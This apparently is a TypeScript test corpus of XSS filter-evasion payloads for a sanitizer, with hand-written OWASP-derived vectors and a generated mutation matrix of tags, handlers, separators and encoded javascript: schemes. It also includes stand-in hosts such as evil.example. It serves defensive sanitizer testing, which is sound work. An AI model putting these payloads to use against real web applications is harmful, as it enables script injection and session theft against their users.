// XSS probe corpus for apps/api/src/core/sanitize.ts (cn/step0).
// Every payload calls X() instead of alert(); the harness defines X and records hits.
// Sources: OWASP XSS Filter Evasion Cheat Sheet patterns (rewritten), classic parser-differential
// vectors, entity-encoded URL schemes, SVG/MathML, style/font/CSS, legacy link types, and
// a generated mutation matrix (tags x handlers x separators x encodings).

const J = 'javascript';
export const hand = [
  // --- OWASP basics
  `<script>X(1)</script>`,
  `<SCRIPT SRC=//x.invalid/x.js></SCRIPT>`,
  `<IMG SRC="javascript:X(2);">`,
  `<IMG SRC=javascript:X(3)>`,
  `<IMG SRC=JaVaScRiPt:X(4)>`,
  `<IMG SRC=\`javascript:X(5)\`>`,
  `<a onmouseover="X(6)">xxs link</a>`,
  `<IMG """><SCRIPT>X(7)</SCRIPT>"\\>`,
  `<IMG SRC=# onmouseover="X(8)">`,
  `<IMG SRC= onmouseover="X(9)">`,
  `<IMG onmouseover="X(10)">`,
  `<IMG SRC=/ onerror="X(11)"></img>`,
  `<img src=x onerror="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000088&#0000040&#0000049&#0000050&#0000041">`,
  `<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#88;&#40;&#49;&#51;&#41;>`,
  `<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000088&#0000040&#0000049&#0000052&#0000041>`,
  `<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x58&#x28&#x31&#x35&#x29>`,
  `<IMG SRC="jav\tascript:X(16);">`,
  `<IMG SRC="jav&#x09;ascript:X(17);">`,
  `<IMG SRC="jav&#x0A;ascript:X(18);">`,
  `<IMG SRC="jav&#x0D;ascript:X(19);">`,
  `<IMG SRC=" &#14;  javascript:X(20);">`,
  `<SCRIPT/XSS SRC="//x.invalid/x.js"></SCRIPT>`,
  `<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^\`=X(21)>`,
  `<<SCRIPT>X(22);//\\<</SCRIPT>`,
  `<SCRIPT SRC=//x.invalid/.j?<B>`,
  `<IMG SRC="\`<javascript:X(23)>\`">`,
  `</TITLE><SCRIPT>X(24);</SCRIPT>`,
  `<INPUT TYPE="IMAGE" SRC="javascript:X(25);">`,
  `<BODY BACKGROUND="javascript:X(26)">`,
  `<IMG DYNSRC="javascript:X(27)">`,
  `<STYLE>li {list-style-image: url("javascript:X(28)");}</STYLE><UL><LI>XSS</br>`,
  `<svg/onload=X(29)>`,
  `<svg><script>X(30)</script></svg>`,
  `<svg><a xlink:href="javascript:X(31)"><text x="20" y="20">x</text></a></svg>`,
  `<svg><animate onbegin=X(32) attributeName=x dur=1s>`,
  `<svg><set href=#a attributeName=href to=javascript:X(33) /><a id=a><text>x</text></a></svg>`,
  `<math><mtext><table><mglyph><style><img src=x onerror=X(34)>`,
  `<math href="javascript:X(35)">CLICKME</math>`,
  `<BGSOUND SRC="javascript:X(36);">`,
  `<BR SIZE="&{X(37)}">`,
  `<LINK REL="stylesheet" HREF="javascript:X(38);">`,
  `<META HTTP-EQUIV="refresh" CONTENT="0;url=javascript:X(39);">`,
  `<IFRAME SRC="javascript:X(40);"></IFRAME>`,
  `<IFRAME SRC=# onmouseover="X(41)"></IFRAME>`,
  `<iframe srcdoc="<script>parent.X(42)</script>"></iframe>`,
  `<iframe src="https://www.youtube.com/embed/abc" onload="X(43)"></iframe>`,
  `<iframe src="https://www.youtube.com/embed/abc?x=1&quot; onload=&quot;X(44)"></iframe>`,
  `<iframe src="https://www.youtube.com.evil.example/embed/abc"></iframe>`,
  `<iframe src="https://player.bilibili.com/player.html?x=&#34;onload=X(45)//"></iframe>`,
  `<embed src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9WCg0Nik+">`,
  `<embed src="javascript:X(47)">`,
  `<object data="javascript:X(48)"></object>`,
  `<TABLE BACKGROUND="javascript:X(49)">`,
  `<TABLE><TD BACKGROUND="javascript:X(50)">`,
  `<DIV STYLE="background-image: url(javascript:X(51))">`,
  `<DIV STYLE="background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063\\0072\\0069\\0070\\0074\\003a\\0058\\0028.1027\\0058.1053\\0053\\0027\\0029'\\0029">`,
  `<DIV STYLE="width: expression(X(52));">`,
  `<IMG STYLE="xss:expr/*XSS*/ession(X(53))">`,
  `<span style="background:url(javascript:X(54))">a</span>`,
  `<span style="background:url(&#106;avascript:X(55))">a</span>`,
  `<span style="font-family:x;}body{background:red">a</span>`,
  `<span style="color:red;behavior:url(x.htc)">a</span>`,
  `<span style="color:expression(X(56))">a</span>`,
  `<span style="background-image:url(//evil.example/track.png)">tracking</span>`,
  `<font face="x" onmouseover=X(57)>f</font>`,
  `<font face="'><img src=x onerror=X(58)>">f</font>`,
  `<font color="red onmouseover=X(59)">f</font>`,
  `<font style="font-family:'</style><img src=x onerror=X(60)>'">f</font>`,
  `<a href="javascript:X(61)">j</a>`,
  `<a href="JaVaScRiPt:X(62)">j</a>`,
  `<a href="java&#x09;script:X(63)">j</a>`,
  `<a href="javascript&colon;X(64)">j</a>`,
  `<a href="javascript&#58X(65)">j</a>`,
  `<a href="javascript&#x3a;X(66)">j</a>`,
  `<a href="javascript&#0000058;X(67)">j</a>`,
  `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;X(68)">j</a>`,
  `<a href="  javascript:X(69)">j</a>`,
  `<a href="\x01javascript:X(70)">j</a>`,
  `<a href="javas&NewLine;cript&colon;X(71)">j</a>`,
  `<a href="javascript&Tab;:X(72)">j</a>`,
  `<a href="data:text/html;base64,PHNjcmlwdD5wYXJlbnQuWCg3Myk8L3NjcmlwdD4=">d</a>`,
  `<a href="vbscript:msgbox(74)">v</a>`,
  `<a href="ed2k://|file|x|1|abc|/&quot; onmouseover=&quot;X(75)">e</a>`,
  `<a href="ed2k://javascript:X(76)">e</a>`,
  `<a href="thunder://QUFqYXZhc2NyaXB0OlgoNzcpWlo=">t</a>`,
  `<a href="magnet:?xt=urn:btih:abc">m-no-slashes</a>`,
  `<a href="magnet://x\" onclick=X(78)">m</a>`,
  `<a href="qvod://x'onclick='X(79)">q</a>`,
  `<a href=ed2k://x onmouseover=X(80)>e</a>`,
  `<a HREF="javascript:X(81)">upper</a>`,
  `<a href="/x" target="_blank">blank</a>`,
  `<a href="//evil.example/login">proto-relative</a>`,
  `<img src="data:image/png;base64,iVBOR" onerror="X(82)">`,
  `<img src="data:image/svg+xml,<svg onload=X(83)>">`,
  `<img src="data:image/png;base64,AAAA&quot; onerror=&quot;X(84)">`,
  `<img src=x:y onerror=X(85)>`,
  `<img src="x" title="</iframe><img src=x onerror=X(86)>">`,
  `<iframe><img title="</iframe><img src=x onerror=X(87)>"></iframe>`,
  `<img src="x"\fonerror="X(88)">`,
  `<img src=x\fonerror=X(89)>`,
  `<img\fsrc=x\fonerror=X(90)>`,
  `<img/src=x/onerror=X(91)>`,
  `<img src=x onerror=X(92)//`,
  `<img src="x` + '`' + ` onerror=X(93)>`,
  `<!--><img src=x onerror=X(94)>-->`,
  `<!---><img src=x onerror=X(95)>-->`,
  `<!-- --!><img src=x onerror=X(96)>-->`,
  `<![CDATA[><img src=x onerror=X(97)>]]>`,
  `<?xml ><img src=x onerror=X(98)>?>`,
  `<% <img src=x onerror=X(99)> %>`,
  `<noscript><p title="</noscript><img src=x onerror=X(100)>">`,
  `<xmp><p title="</xmp><img src=x onerror=X(101)>">`,
  `<textarea><p title="</textarea><img src=x onerror=X(102)>">`,
  `<style><p title="</style><img src=x onerror=X(103)>">`,
  `<title><p title="</title><img src=x onerror=X(104)>">`,
  `<plaintext><p>x`,
  `<table><img src=x onerror=X(105)></table>`,
  `<a href="x"><a href="y" onclick=X(106)>nested</a></a>`,
  `<b <img src=x onerror=X(107)>>`,
  `<b title="x"<img src=x onerror=X(108)>>`,
  `<b title='x' "onmouseover"=X(109)>q</b>`,
  `<div style="x:1" style="width:expression(X(110))">dup</div>`,
  `<p title=x title="y" onclick=X(111)>dup-attr</p>`,
  `<\x00script>X(112)</script>`,
  `<scr\x00ipt>X(113)</scr\x00ipt>`,
  `<img src=x on\x00error=X(114)>`,
  `\u00c0\u00bcscript\u00c0\u00beX(115)\u00c0\u00bc/script\u00c0\u00be`,
  `<span class="fixed inset-0 z-50 bg-white">FULL-PAGE OVERLAY (UI redress)</span>`,
  `<img name="cookie" src="data:image/png;base64,AAAA">`,
  `<img name="getElementById" src="data:image/png;base64,AAAA">`,
  `<img name="createElement" src="data:image/png;base64,AAAA">`,
  `<embed name="querySelector" src="https://www.youtube.com/embed/abc">`,
  `<a name="X" href="/">clobber-global?</a>`,
  `<area href="javascript:X(116)">`,
  `<area shape=rect coords=0,0,100,100 href="javascript:X(117)">`,
  `<fieldset><legend onclick=X(118)>l</legend></fieldset>`,
  `<section style="min-height:80000px;margin:-500px 0 0 -500px">huge</section>`,
  `<pre><code><img src=x onerror=X(119)></code></pre>`,
  `<blockquote cite="javascript:X(120)">q</blockquote>`,
  `<div type="text/html" value="javascript:X(121)">t</div>`,
  `<img src="https://evil.example/x.png?&lt;script&gt;">`,
  `<img src="x" width="100px;" height="80001">`,
  `<a href="https://ok.example/" title="&#34;&#62;&#60;img src=x onerror=X(122)&#62;">ent-title</a>`,
  `<img src="/api/attachments/1/preview" alt="&quot;&gt;&lt;svg onload=X(123)&gt;">`,
  `<a href="h&#116;tps://ok.example" onmouseover=X(124)>entity-http</a>`,
  `<a href="https:&#47;&#47;evil.example">entity-slashes</a>`,
  `<a href="https://a.example\\@evil.example">backslash</a>`,
  `<a href="http://[::1]:80/">ipv6</a>`,
  `<multicol onclick=X(125)>m</multicol>`,
  `<menu onclick=X(126)><li>m</li></menu>`,
  `<img src=x id=x tabindex=1 onfocus=X(127) autofocus>`,
  `<details open ontoggle=X(128)>`,
  `<video><source onerror=X(129)></video>`,
  `<audio src=x onerror=X(130)>`,
  `<marquee onstart=X(131)>`,
  `<form action="javascript:X(132)"><button>b</button></form>`,
  `<base href="javascript:X(133)//">`,
  `<template><img src=x onerror=X(134)></template>`,
  `<x onclick=X(135)>custom</x>`,
  `<div><img src=x onerror=X(136)></div></x></y>`,
  `</b></i><img src=x onerror=X(137)>`,
];

// --- generated mutation matrix
const tags = ['img', 'a', 'b', 'font', 'span', 'div', 'iframe', 'embed', 'table', 'td', 'p', 'area', 'svg', 'math', 'input', 'video', 'details'];
const handlers = ['onerror', 'onload', 'onmouseover', 'onfocus', 'onclick', 'onanimationstart', 'onpointerenter', 'ontoggle'];
const seps = [' ', '/', '\t', '\n', '\r', '\f', '\x0b', '\u00a0', ' /', '"', "'"];
const quotes = [(v) => `"${v}"`, (v) => `'${v}'`, (v) => v, (v) => '`' + v + '`'];
const schemes = [
  `${J}:`, 'JAVASCRIPT:', ' javascript:', 'java\tscript:', 'java&#9;script:', 'java&#x0a;script:', 'javascript&#58;',
  'javascript&#x3A;', 'javascript&#0058', 'javascript&colon;', '&#x6a;avascript:', '%6aavascript:', 'jav\u0000ascript:',
  'data:text/html,', 'vbscript:', 'ed2k://', 'thunder://', 'magnet://', 'qvod://', 'ed2k://x/../javascript:', 'https://x.example/"><',
];
const urlAttrs = ['href', 'src', 'background', 'dynsrc', 'lowsrc', 'action', 'formaction', 'data', 'xlink:href', 'cite', 'poster'];

export function generated() {
  const out = [];
  let n = 1000;
  for (const t of tags) for (const h of handlers) for (const s of seps) {
    const q = quotes[n % quotes.length];
    out.push(`<${t}${s}src=x${s}${h}=${q(`X(${n})`)}>z</${t}>`);
    n++;
  }
  for (const t of ['a', 'img', 'iframe', 'embed', 'area', 'table', 'td', 'div', 'font']) for (const a of urlAttrs) for (const sc of schemes) {
    for (const q of quotes.slice(0, 3)) {
      out.push(`<${t} ${a}=${q(`${sc}X(${n})`)}>z</${t}>`);
      n++;
    }
  }
  for (const sc of schemes) for (const prop of ['background', 'background-image', 'font', 'font-family', 'color', 'border', 'margin', 'padding', 'width']) {
    out.push(`<span style="${prop}:url(${sc}X(${n}))">s</span>`);
    n++;
    out.push(`<span style="${prop}:x;background:url(${sc}X(${n}))">s</span>`);
    n++;
  }
  return out;
}
